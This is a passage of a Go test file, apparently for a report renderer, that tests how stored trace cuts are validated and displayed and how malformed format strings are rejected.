		for _, dBytes := range []int64{-1, 0, 1} {
			for _, dCap := range []int64{-1, 0, 1} {
				add(fmt.Sprintf("sum-cap %+d", dCap), maxInlineTrace+dCap, dFile, dBytes, dCap <= 0)
			}
			// Far under the cap, so only the file comparisons decide.
			add("a 10-byte sum", 10, dFile, dBytes, true)
		}
	}
	big := int64(math.MaxInt64)
	for _, r := range []cutRow{
		{"head -1", ReportTrace{Bytes: 10, HeadBytes: -1, TailBytes: 1}, 10, false},
		{"tail -1", ReportTrace{Bytes: 10, HeadBytes: 1, TailBytes: -1}, 10, false},
		{"both -1", ReportTrace{Bytes: 10, HeadBytes: -1, TailBytes: -1}, 10, false},
		{"head 0, tail 0", ReportTrace{Bytes: 10}, 10, true},
		{"head alone over the cap", ReportTrace{Bytes: big, HeadBytes: maxInlineTrace + 1}, big, false},
		{"tail alone over the cap", ReportTrace{Bytes: big, TailBytes: maxInlineTrace + 1}, big, false},
		{"head alone at the cap", ReportTrace{Bytes: big, HeadBytes: maxInlineTrace}, big, true},
		{"tail alone at the cap", ReportTrace{Bytes: big, TailBytes: maxInlineTrace}, big, true},
		{"head max", ReportTrace{Bytes: big, HeadBytes: big, TailBytes: 1}, big, false},
		{"tail max", ReportTrace{Bytes: big, HeadBytes: 1, TailBytes: big}, big, false},
		{"both max", ReportTrace{Bytes: big, HeadBytes: big, TailBytes: big}, big, false},
		{"head max, tail -max", ReportTrace{Bytes: big, HeadBytes: big, TailBytes: -big}, big, false},
	} {
		rows = append(rows, r)
	}
	return rows
}

// The one guard on a stored cut, the product of its comparisons; and with a
// failing guard RenderReport writes nothing and returns ErrCut.
func TestReportCutGuard(t *testing.T) {
	rows := cutGuardRows()
	if len(rows) != 27+9+12 {
		t.Fatalf("%d rows, want 48", len(rows))
	}
	var file []byte
	for _, r := range rows {
		err := CheckCut(r.c, r.fileLen)
		if (err == nil) != r.ok || (err != nil && !errors.Is(err, ErrCut)) {
			t.Errorf("%s: CheckCut = %v, want ok=%v", r.name, err, r.ok)
		}
		if r.fileLen > 2*maxInlineTrace {
			continue // the rows of a huge file have no file to render
		}
		if int64(len(file)) < r.fileLen {
			file = bytes.Repeat([]byte("abcdefg\n"), int(r.fileLen)/8+1)
		}
		doc := plainReport("")
		doc.Trace = r.c
		var b bytes.Buffer
		err = RenderReport(&b, doc, file[:r.fileLen])
		if r.ok != (err == nil) || (!r.ok && (b.Len() != 0 || !errors.Is(err, ErrCut))) {
			t.Errorf("%s: RenderReport = %v and %d bytes, want ok=%v and nothing written on a refusal", r.name, err, b.Len(), r.ok)
		}
	}
}

// The page shows exactly the stored cut: the bytes it names and the omitted
// count it stores, which here no recount gives and Cut would not choose.
func TestReportShowsStoredCut(t *testing.T) {
	var lines []string
	for i := 0; i < 30; i++ {
		lines = append(lines, fmt.Sprintf("line-%02d", i))
	}
	trace := strings.Join(lines, "\n") + "\n"
	head, tail := strings.Join(lines[:3], "\n")+"\n", strings.Join(lines[28:], "\n")+"\n"
	r := plainReport(trace)
	r.Trace.HeadBytes, r.Trace.TailBytes, r.Trace.OmittedLines = int64(len(head)), int64(len(tail)), 999
	if c := Cut([]byte(trace)); c.HeadBytes == r.Trace.HeadBytes || c.OmittedLines == 999 {
		t.Fatal("the stored cut is the one Cut computes; the row tests nothing")
	}
	out := renderReport(t, r, trace)
	for _, want := range []string{
		`data-slice="first" data-file="trace.txt" data-cut="trace">` + head + `</div>`,
		`data-slice="last" data-file="trace.txt" data-cut="trace">` + tail + `</div>`,
		`<span data-f="trace.omitted_lines">999</span>`,
	} {
		if !strings.Contains(out, want) {
			t.Errorf("page lacks %q", want)
		}
	}
	for _, l := range lines[3:28] {
		if strings.Contains(out, l) {
			t.Errorf("page shows %s, which the cut omits", l)
		}
	}
}

// TestDecodeReportQuotesFormat: the format refusal comes before CheckGraphic,
// so it quotes a format JSON leaves as it is (a bidi override, DEL).
func TestDecodeReportQuotesFormat(t *testing.T) {
	for _, r := range []rune{0x202e, 0x7f} {
		_, err := DecodeReport(bytes.NewReader(setAt(t, "format", "mangosim-report/9"+string(r))))
		if !errors.Is(err, ErrReportFormat) || strings.ContainsRune(err.Error(), r) {
			t.Errorf("U+%04X: %v; want ErrReportFormat with the rune quoted", r, err)
		}
	}
}
